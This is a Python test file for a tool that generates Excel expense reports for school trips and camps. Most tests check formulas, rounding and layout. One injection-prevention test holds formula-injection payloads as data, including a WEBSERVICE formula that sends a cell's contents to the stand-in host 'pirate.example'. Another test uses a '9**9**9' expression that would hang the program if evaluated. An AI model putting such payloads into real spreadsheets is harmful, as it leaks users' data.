import datetime as dt
import io

import openpyxl

from decompte.excel import build_workbook, output_filename
from decompte.models import DecompteRow, Dossier, Effectifs


def make(type_activite, rows):
    return Dossier(id="t", filename="ANS100325.pdf", numero="ANS100325", type_activite=type_activite, classe="5P/1", enseignant="C. Ansermet",
                   date_debut="10.03.2025", date_fin="10.03.2025", effectifs=Effectifs(eleves=77, enseignants_dgeo=6, autres=2), rows=rows)


def load(data):
    return openpyxl.load_workbook(io.BytesIO(data)).worksheets[0]


def test_course_one_row_removes_unused_template_rows():
    d = make("course", [DecompteRow(rubrique="Transport", libelle="pces 1-4 (6*2.80)", mode="direct", cout_direct=33.6)])
    ws = load(build_workbook(d, today=dt.date(2025, 4, 25)))
    assert ws["C5"].value == "5P/1" and ws["C6"].value == "C. Ansermet" and ws["C7"].value == "Course d'école"
    assert ws["C8"].value == dt.datetime(2025, 3, 10) and ws["J8"].value == "ANS100325"
    assert (ws["D11"].value, ws["E11"].value, ws["F11"].value, ws["G11"].value) == (2, 77, 6, "=SUM(D11:F11)")
    assert ws["B12"].value == "Transport" and ws["C12"].value == "pces 1-4 (6*2.80)"
    assert ws["H12"].value is None and ws["I12"].value == 33.6 and ws["J12"].value == "=I12"  # ligne saisie à la main : montant
    assert "Total du remboursement" in ws["B13"].value
    assert ws["J13"].value == "=MROUND(SUM(J12:J12),0.05)"
    assert "B13:I13" in {str(r) for r in ws.merged_cells.ranges}
    assert ws["G16"].value == "Date :" and ws["I16"].value == dt.datetime(2025, 4, 25)
    assert "I16:J16" in {str(r) for r in ws.merged_cells.ranges}


def test_course_prorata_row_keeps_formula():
    d = make("course", [DecompteRow(rubrique="Transport", libelle="pce 1 (1*5.50)", mode="direct", cout_direct=5.5),
                        DecompteRow(rubrique="Activité", libelle="pce 2", mode="prorata", cout_total=300.0)])
    ws = load(build_workbook(d))
    assert ws["H13"].value == 300.0 and ws["I13"].value == "=IFERROR(H13/$G$11*$F$11,0)" and ws["J13"].value == "=I13"
    assert ws["J14"].value == "=MROUND(SUM(J12:J13),0.05)"


def test_more_rows_than_template_inserts_styled_rows():
    rows = [DecompteRow(rubrique="Transport", libelle=f"pce {i}", mode="prorata", cout_total=10.0 * i) for i in range(1, 6)]
    d = make("course", rows)
    ws = load(build_workbook(d))
    for i in range(5):
        r = 12 + i
        assert ws.cell(r, 2).value == "Transport" and ws.cell(r, 9).value == f"=IFERROR(H{r}/$G$11*$F$11,0)"
        assert ws.cell(r, 3).border.left.style is not None  # style copié
    assert ws["J17"].value == "=MROUND(SUM(J12:J16),0.05)"
    assert "B17:I17" in {str(r) for r in ws.merged_cells.ranges}
    assert ws.print_area.endswith("$K$21")


def test_camp_template_and_date_range():
    d = make("camp", [DecompteRow(rubrique="Hébergement", libelle="pce 1", mode="prorata", cout_total=2000.0)])
    d.date_fin = "14.03.2025"
    d.activite = "Camp de ski"
    ws = load(build_workbook(d))
    assert ws["C7"].value == "Camp – Camp de ski" and ws["C8"].value == "10.03.2025 – 14.03.2025"
    assert ws["B12"].value == "Hébergement" and ws["J13"].value == "=MROUND(SUM(J12:J12),0.05)"


def test_signature_date_from_dossier():
    d = make("course", [DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=5.5)])
    d.date_decompte = "16.12.2025"
    ws = load(build_workbook(d, today=dt.date(2026, 1, 1)))
    assert ws["I16"].value == dt.datetime(2025, 12, 16)
    d.date_decompte = "pas une date"
    ws = load(build_workbook(d, today=dt.date(2026, 1, 1)))
    assert ws["I16"].value == dt.datetime(2026, 1, 1)


def test_output_filename():
    assert output_filename(make("course", [])) == "ANS100325.xlsx"


def test_direct_row_writes_ticket_total_and_formula():
    d = make("course", [DecompteRow(rubrique="Transport", libelle="pces 1-4 (6*2.80 + 6*4.20 + 2*2.10)", mode="direct", cout_total=339.2, cout_direct=46.2, formule="6*2.80 + 6*4.20 + 2*2.10"),
                        DecompteRow(rubrique="Activité", libelle="pce 5", mode="prorata", cout_total=300.0)])
    ws = load(build_workbook(d))
    # billets : H vide (comme à la main), part État en I sous forme de formule montrant les tarifs retenus
    assert ws["H12"].value is None and ws["I12"].value == "=ROUND(6*2.80+6*4.20+2*2.10,2)" and ws["J12"].value == "=I12"
    # montant global : coût total en H, règle de trois du modèle en I
    assert ws["H13"].value == 300.0 and ws["I13"].value == "=IFERROR(H13/$G$11*$F$11,0)"
    # détail incohérent avec le montant (ligne retouchée à la main) : le montant l'emporte
    d2 = make("course", [DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_total=50.0, cout_direct=12.0, formule="2*5.50")])
    ws2 = load(build_workbook(d2))
    assert ws2["I12"].value == 12.0
    # formule en EUR convertie : « 2*10.00 EUR*0.9500 »
    d3 = make("course", [DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=19.0, formule="2*10.00 EUR*0.9500")])
    ws3 = load(build_workbook(d3))
    assert ws3["I12"].value == "=ROUND(2*10.00*0.9500,2)"


# ---------------------------------------------------------------------------
# Relecture de septembre
# ---------------------------------------------------------------------------


def test_formule_de_ligne_hostile_ou_incoherente_donne_le_montant():
    from decompte.excel import _direct_formula

    # « 9**9**9 » : une expression Python évaluée telle quelle bloquerait le programme
    row = DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=33.6, formule="9**9**9")
    assert _direct_formula(row) == 33.6
    # formule qui ne retombe pas sur le montant (ligne retouchée à la main) : le montant fait foi
    assert _direct_formula(DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=33.6, formule="2*2.80")) == 33.6
    # formule cohérente : elle est écrite dans la case
    assert _direct_formula(DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=33.6, formule="6*2.80 + 6*2.80")) == "=ROUND(6*2.80+6*2.80,2)"
    # tarifs en EUR : la devise est retirée, le taux reste un facteur
    assert _direct_formula(DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=21.7, formule="2*10.00 EUR*1.0850")) == "=ROUND(2*10.00*1.0850,2)"


def test_la_formule_des_tarifs_tombe_au_centime_sur_la_part_de_la_page():
    from decompte.excel import _direct_formula

    # 10 × 45.00 EUR × 0.9242 = 415.89 dans l'Excel, pour une part de 415.90 à la page (taux exact
    # 0.924211…) : la formule passait (un centime toléré) et l'Excel ne disait plus la même chose
    row = DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=415.9, formule="10*45.00 EUR*0.9242")
    assert _direct_formula(row) == 415.9
    # 1 × 10.10 × 0.95 = 9.595 : ROUND de l'Excel donne 9.60, comme la page
    assert _direct_formula(DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=9.6, formule="1*10.10 EUR*0.9500")) == "=ROUND(1*10.10*0.9500,2)"
    # tarif en EUR avec d'autres : arrondi à part, comme la page le compte
    mix = DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=18.0, formule="2*4.20 + 1*10.10 EUR*0.9500")
    assert _direct_formula(mix) == "=ROUND(2*4.20+ROUND(1*10.10*0.9500,2),2)"
    two = DecompteRow(rubrique="Transport", libelle="pce 1", mode="direct", cout_direct=19.2, formule="1*10.10 EUR*0.9500 + 1*10.10 EUR*0.9500")
    assert _direct_formula(two) == "=ROUND(ROUND(1*10.10*0.9500,2)+ROUND(1*10.10*0.9500,2),2)"


def test_colonne_h_comme_sur_les_decomptes_faits_a_la_main():
    """Décomptes faits à la main : une ligne en règle de trois porte en H la somme de ses pièces
    (« =1482.5+1481.37 »), une ligne de billets laisse H vide (« =15+15+15+15 » en I)."""
    d = make("course", [
        DecompteRow(rubrique="Transport", libelle="Pces 35-36 (4*12.00)", mode="direct", cout_total=552.0, cout_direct=48.0, formule="4*12.00"),
        DecompteRow(rubrique="Hébergement", libelle="Pces 31-32 (1395.4+1388.15)", mode="prorata", cout_total=2783.55, montants=[1395.4, 1388.15]),
        DecompteRow(rubrique="Activité", libelle="Pce 4", mode="prorata", cout_total=300.0, montants=[300.0]),
        # avoir (montant négatif) : écrit avec un « - »
        DecompteRow(rubrique="Autre", libelle="Pces 5+7 (120-20)", mode="prorata", cout_total=100.0, montants=[120.0, -20.0]),
        # montant retouché à la main : il ne correspond plus aux pièces, c'est lui qui est écrit
        DecompteRow(rubrique="Nourriture", libelle="Pces 2-3", mode="prorata", cout_total=450.0, montants=[396.0, 57.5]),
    ])
    ws = load(build_workbook(d))
    assert ws["H12"].value is None and ws["I12"].value == "=ROUND(4*12.00,2)"
    assert ws["H13"].value == "=1395.4+1388.15" and ws["I13"].value == "=IFERROR(H13/$G$11*$F$11,0)"
    assert ws["H14"].value == 300.0
    assert ws["H15"].value == "=120-20"
    assert ws["H16"].value == 450.0


def test_effectifs_dans_les_cases_d11_e11_f11():
    """F11 (titré·e·s) = enseignant·e·s DGEO + J+S ; D11 (non titré·e·s) = moniteurs J+S + autres ;
    E11 = élèves ; G11 reste la formule du modèle (somme)."""
    d = make("camp", [DecompteRow(rubrique="Activité", libelle="Pce 1", mode="prorata", cout_total=1000.0)])
    d.effectifs = Effectifs(eleves=17, enseignants_dgeo=2, enseignants_js=1, moniteurs_js=2, autres=3)
    ws = load(build_workbook(d))
    assert (ws["D11"].value, ws["E11"].value, ws["F11"].value, ws["G11"].value) == (5, 17, 3, "=SUM(D11:F11)")


def test_montants_comptes_en_entier_dans_la_colonne_i():
    from decompte.excel import _direct_formula

    # « Pce 2 (3.60+20.30) » : la somme en formule ; « Pce 8 » : le montant seul (56), comme à la main
    assert _direct_formula(DecompteRow(rubrique="Nourriture", libelle="Pce 2 (3.60+20.30)", mode="direct", cout_direct=23.9, formule="3.60 + 20.30")) == "=ROUND(3.60+20.30,2)"
    assert _direct_formula(DecompteRow(rubrique="Voiture de camp", libelle="Pce 8", mode="direct", cout_direct=56.0, formule="56.00")) == 56.0
    # partie d'une facture en EUR comptée en entier : la conversion reste dans la formule
    assert _direct_formula(DecompteRow(rubrique="Activité", libelle="Pce 4", mode="direct", cout_direct=196.62,
                                       formule="2*6.00 + 200.00 EUR*0.9231")) == "=ROUND(2*6.00+ROUND(200.00*0.9231,2),2)"


def test_deductions_soustraites_dans_les_colonnes_h_et_i():
    from decompte.excel import _direct_formula

    # règle de trois : « =…+101.75-11.3 » comme le décompte fait à la main
    d = make("camp", [DecompteRow(rubrique="Activité", libelle="Pces 27-28 (313.55+101.75-(12*0.9415))", mode="prorata",
                                  cout_total=404.0, montants=[313.55, 101.75, -11.3])])
    assert load(build_workbook(d))["H12"].value == "=313.55+101.75-11.3"
    # en entier : la déduction en francs dans la formule de la colonne I
    assert _direct_formula(DecompteRow(rubrique="Nourriture", libelle="Pce 2 (24.00-(3*0.9400))", mode="direct", cout_direct=21.18,
                                       formule="24.00 + -2.82")) == "=ROUND(24.00-2.82,2)"


def test_impression_en_tete_du_modele_et_une_page():
    import zipfile

    long = "Pces 9-19 (" + "+".join(f"{100 + i * 7.35:.2f}" for i in range(11)) + ")"
    d = make("camp", [DecompteRow(rubrique="Nourriture", libelle=long, mode="prorata", cout_total=1000.0),
                      DecompteRow(rubrique="Autre", libelle="Pce 4", mode="prorata", cout_total=20.0)])
    data = build_workbook(d)
    xml = zipfile.ZipFile(io.BytesIO(data)).read("xl/worksheets/sheet1.xml").decode("utf-8")
    # l'adresse de l'établissement garde ses retours à la ligne et son gras (openpyxl écrivait « _x000a_ »)
    assert "_x000a_" not in xml
    assert '&amp;"-,Gras"Etablissement primaire et secondaire \r\nde Blonay' in xml
    ws = load(data)
    # « Ajuster à 1 page », et la colonne Description élargie au libellé, comme sur les décomptes faits à la main
    assert ws.sheet_properties.pageSetUpPr.fitToPage and ws.page_setup.fitToHeight in (1, None)
    assert ws.column_dimensions["C"].width >= len(long) * 0.95
    # un libellé démesuré (soixante pièces) passe à la ligne au lieu d'élargir la page sans fin
    tres_long = "Pces 1-60 (" + "+".join(f"{10 + i:.2f}" for i in range(60)) + ")"
    ws = load(build_workbook(make("course", [DecompteRow(rubrique="Autre", libelle=tres_long, mode="prorata", cout_total=1000.0)])))
    assert ws.column_dimensions["C"].width == 100 and ws["C12"].alignment.wrap_text


def test_un_texte_du_formulaire_ne_devient_jamais_une_formule():
    """Classe, responsable, numéro, rubrique, libellé : écrits comme du texte, quoi qu'ils contiennent."""
    piege = '=IFERROR(WEBSERVICE("http://pirate.example/?"&J20),"")&"A. Berger"'
    d = Dossier(id="t", filename="x.pdf", numero="=1+1", type_activite="camp", activite="=HYPERLINK(\"http://pirate.example\")", classe="+33", enseignant=piege,
                date_debut="10.03.2025", date_fin="12.03.2025", effectifs=Effectifs(eleves=20, enseignants_dgeo=2),
                rows=[DecompteRow(rubrique="@SUM(A1)", libelle="-2+3 pce 1", mode="direct", cout_direct=10.0),
                      DecompteRow(rubrique="Transport", libelle="pce 2\x00\x0b (1*5.50)", mode="direct", cout_direct=5.5)])
    data = build_workbook(d)
    ws = load(data)
    cases = {"C5": "+33", "C6": piege, "J8": "=1+1", "B12": "@SUM(A1)", "C12": "-2+3 pce 1"}
    for ref, attendu in cases.items():
        c = ws[ref]
        assert c.value == attendu, ref
        assert c.data_type == "s", f"{ref} est une formule"
        assert c.quotePrefix is True, f"{ref} : sans l'apostrophe, la cellule rééditée redeviendrait une formule"
    assert ws["C7"].value.startswith("Camp – =HYPERLINK") and ws["C7"].data_type == "s"
    # les caractères qu'un classeur refuse sont retirés au lieu de faire échouer l'enregistrement
    assert ws["C13"].value == "pce 2 (1*5.50)"
    # un texte ordinaire reste un texte ordinaire, sans apostrophe
    assert ws["B13"].value == "Transport" and not ws["B13"].quotePrefix
    # dans le fichier lui-même : aucune de ces chaînes n'est rangée comme formule
    import zipfile
    feuille = zipfile.ZipFile(io.BytesIO(data)).read("xl/worksheets/sheet1.xml").decode("utf8")
    import re
    formules = re.findall(r"<f[^>]*>([^<]*)</f>", feuille)
    assert formules, "les formules du modèle ont disparu"
    assert not any(mot in f for f in formules for mot in ("WEBSERVICE", "HYPERLINK", "pirate", "1+1", "A1")), formules
    # les formules du modèle, elles, sont toujours là
    assert ws["G11"].value == "=SUM(D11:F11)"


def test_un_produit_ne_se_lit_quavec_des_chiffres_ordinaires():
    from decompte.excel import TERM_RE
    assert TERM_RE.fullmatch("6*2.80")
    assert not TERM_RE.fullmatch("\u0666*2.80"), "un chiffre d'un autre alphabet donnait une formule invalide"
